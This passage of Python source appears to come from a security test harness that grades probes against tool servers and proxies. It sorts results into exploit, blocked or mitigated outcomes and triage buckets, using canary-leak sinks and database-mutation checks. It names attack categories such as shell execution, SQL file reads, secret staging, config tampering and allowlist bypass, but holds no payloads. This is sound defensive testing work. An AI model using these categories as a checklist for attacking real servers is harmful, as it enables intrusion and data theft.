    elif not is_proxy and final_kind in ("error", "error_result"):
        outcome = "SERVER_ERROR"
        attribution_source = "downstream"
        block_mechanism = "downstream_server_error"
    elif final_kind == "no_reply" or adapter_status != "OK":
        outcome = "TIMEOUT_OR_NO_REPLY"
        attribution_source = "unknown"
        block_mechanism = "timeout_or_no_reply"
    elif final_kind == "result":
        if probe["kind"] == "benign":
            if expected_changes_ok:
                outcome = "ALLOWED_OK"
                attribution_source = "none"
                block_mechanism = "allowed"
            else:
                outcome = "DOWNSTREAM_ERROR" if is_proxy else "SERVER_ERROR"
                attribution_source = "downstream"
                block_mechanism = "sentinel_not_changed"
        elif probe["category"] == "batch_traversal":
            low_rep = serialized_replies.lower()
            if not canary_leaks and (
                "access denied" in low_rep or "outside allowed" in low_rep or "error" in low_rep
            ):
                outcome = "PARTIAL_DENIED"
                attribution_source = "downstream"
                block_mechanism = "downstream_partial_denied"
            else:
                outcome = "EXPLOIT_EFFECT"
                attribution_source = "none"
                block_mechanism = "exploit_effect"
        else:
            exploit_observed = probe["category"] in (
                "wire_duplicate_key",
                "wire_invalid_id",
                "wire_oversized_frame",
                "repo_scope_escape",
                "recursive_search",
                "recursive_tree",
                "secret_stage",
                "invisible_unicode_arg",
                "canary_persistence",
                "config_tamper",
                "shell_exec",
                "sql_read_secret",
                "sql_write_or_exec",
                "sql_lfi",
                "existence_oracle",
                "formula_injection",
                "unicode_arg_attack",
                "unicode_design_choice",
                "unicode_canary_split",
                "database_schema_tamper",
                "allowlist_bypass",
            )
            if exploit_observed:
                outcome = "EXPLOIT_EFFECT"
                attribution_source = "none"
                block_mechanism = "exploit_effect"
            else:
                outcome = "ALLOWED_OK"
                attribution_source = "none"
                block_mechanism = "allowed"
    else:
        outcome = "DOWNSTREAM_ERROR" if is_proxy else "SERVER_ERROR"
        attribution_source = "downstream"
        block_mechanism = "malformed_reply"

    # Pre-triage bucket hint
    if probe["kind"] == "benign":
        if outcome == "ALLOWED_OK":
            triage_hint = "BENIGN_PASS"
        elif outcome == "BLOCKED_APPROVAL_REQUIRED":
            triage_hint = "BENIGN_HELD"
        elif outcome == "TIMEOUT_OR_NO_REPLY":
            triage_hint = "BENIGN_TIMEOUT"
        elif outcome == "DOWNSTREAM_ERROR":
            triage_hint = "BENIGN_DOWNSTREAM_ERR"
        elif outcome == "SERVER_ERROR":
            triage_hint = "BENIGN_ERR"
        else:
            triage_hint = "BENIGN_FP"
    else:
        if outcome == "EXPLOIT_EFFECT":
            triage_hint = probe.get("bucket_if_exploited", "B_CANDIDATE")
        elif outcome in ("BLOCKED_DENY", "BLOCKED_APPROVAL_REQUIRED", "BLOCKED_AAD_SEVERED"):
            triage_hint = blocked_hint
        elif outcome == "PARTIAL_DENIED":
            triage_hint = "C_DOWNSTREAM_MITIGATED" if is_proxy else "C_MITIGATED"
        elif outcome == "DOWNSTREAM_ERROR" and is_proxy:
            if attribution_source == "downstream" and block_mechanism not in (
                "downstream_transport_error",
                "downstream_malformed_response",
            ):
                triage_hint = "C_DOWNSTREAM_MITIGATED"
            else:
                triage_hint = "NEEDS_REVIEW"
        elif outcome == "SERVER_ERROR":
            triage_hint = "C_MITIGATED"
        else:
            triage_hint = "NEEDS_REVIEW"

    out = {
        "outcome": outcome,
        "triage_hint": triage_hint,
        "attribution_source": attribution_source,
        "block_mechanism": block_mechanism,
        "canary_leaks": canary_leaks,
        "sentinel_changes": sentinel_changes,
        "sink_event_count": len(sink_events),
        "loopback_hit_count": len(loopback_hits),
        "db_mutation_detected": db_mutation_detected,
        "reply_kinds": reply_kinds,
        "last_error_code": err_code,
        "exit_code": exit_code,
    }
    if probe.get("expect_canary_priority"):
        out["canary_priority_triggered"] = bool(
            outcome == "BLOCKED_AAD_SEVERED"
            or block_mechanism in ("mellyn_aad", "mellyn_scanner", "pipelock_input_dlp", "pipelock_response_canary")
        )
    return out


def merge_sink_events(
    classification: dict[str, Any],
    *,
    probe: dict[str, Any],
    arm: str,
    sink_events: list[dict[str, Any]],
) -> dict[str, Any]:
    """Fold out-of-band `rtab-wild-sink` events into a container's probe classification."""
    out = dict(classification)
    out["sink_event_count"] = len(sink_events)
    if not sink_events or probe.get("skip_reason"):
        return out

    leaks = set(out.get("canary_leaks") or [])
    for ev in sink_events:
        for mk in ev.get("matched_canary_kinds", []):
            leaks.add(str(mk))
    out["canary_leaks"] = sorted(leaks)

    if probe["kind"] == "adversarial":
        watched = set(probe.get("canary_watch", []))
        watched_sink_leak = any(k in watched for k in leaks)
        if (
            watched_sink_leak
            or probe.get("expect_no_sink_hit")
            or (probe["category"] == "redirect_ssrf" and _redirect_hit(sink_events))
        ):
            out["outcome"] = "EXPLOIT_EFFECT"
            out["triage_hint"] = probe.get("bucket_if_exploited", "B_CANDIDATE")
            out["attribution_source"] = "none"
            out["block_mechanism"] = "exploit_effect"
    return out


def merge_db_oracle(
    classification: dict[str, Any],
    *,
    probe: dict[str, Any],
    arm: str,
    db_oracle: dict[str, Any] | None,
) -> dict[str, Any]:
    """Fold out-of-band Postgres/SQLite mutation checks into probe classification."""
    out = dict(classification)
    mutated = bool((db_oracle or {}).get("mutated"))
    out["db_mutation_detected"] = bool(out.get("db_mutation_detected") or mutated)
    if not out["db_mutation_detected"] or probe.get("skip_reason"):
        return out
    if probe["kind"] == "adversarial":
        out["outcome"] = "EXPLOIT_EFFECT"
        out["triage_hint"] = probe.get("bucket_if_exploited", "A_CANDIDATE")
        out["attribution_source"] = "none"
        out["block_mechanism"] = "exploit_effect"
    return out

